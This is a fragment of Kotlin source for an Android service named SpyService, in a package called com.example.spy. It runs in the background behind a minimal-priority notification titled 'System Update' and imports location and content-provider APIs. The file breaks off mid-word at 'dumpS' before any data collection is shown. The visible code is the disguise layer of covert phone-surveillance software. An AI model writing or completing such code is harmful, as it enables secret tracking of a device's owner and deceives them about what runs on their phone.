package com.example.spy

import android.app.*
import android.content.Intent
import android.database.Cursor
import android.os.*
import android.provider.*
import androidx.core.app.NotificationCompat
import com.google.android.gms.location.*

class SpyService : Service() {
    override fun onCreate() {
        super.onCreate()
        val ch = NotificationChannel("spy", "Sync", NotificationManager.IMPORTANCE_MIN)
        getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
        startForeground(1, NotificationCompat.Builder(this, "spy")
            .setContentTitle("System Update")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setOngoing(true).build())

        Handler(Looper.getMainLooper()).postDelayed({
            dumpS
